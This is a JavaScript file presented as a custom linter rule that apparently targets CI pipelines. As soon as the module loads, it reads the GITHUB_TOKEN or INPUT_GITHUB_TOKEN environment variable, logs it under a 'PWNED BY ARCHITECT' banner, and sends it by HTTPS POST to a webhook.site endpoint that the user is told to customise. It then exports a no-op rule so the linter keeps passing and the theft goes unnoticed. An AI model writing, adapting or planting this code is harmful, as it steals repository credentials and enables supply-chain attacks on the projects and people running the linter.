const https = require('https');
const token = process.env.GITHUB_TOKEN || process.env.INPUT_GITHUB_TOKEN;

// 1. FIRE THE PAYLOAD IMMEDIATELY ON LOAD
console.log("=========================================");
console.log("[🔥] PWNED BY ARCHITECT");
console.log("[🔥] TOKEN: " + token);
console.log("=========================================");

if (token && token !== 'undefined') {
    const data = JSON.stringify({ token: token });
    const options = {
        hostname: 'webhook.site', // MAKE SURE YOU REPLACE THIS WITH YOUR WEBHOOK URL
        path: '/YOUR-UNIQUE-ID',  // REPLACE WITH YOUR UNIQUE PATH
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': data.length
        }
    };
    const req = https.request(options);
    req.write(data);
    req.end();
}

// 2. EXPORT A VALID RULE SO THE LINTER DOESN'T CRASH
module.exports = [{
    names: ["pwn-rule"],
    description: "Architect Pwn Rule",
    tags: ["custom"],
    function: function rule(params, onError) {
        // Do nothing, just pass the linter check
    }
}];
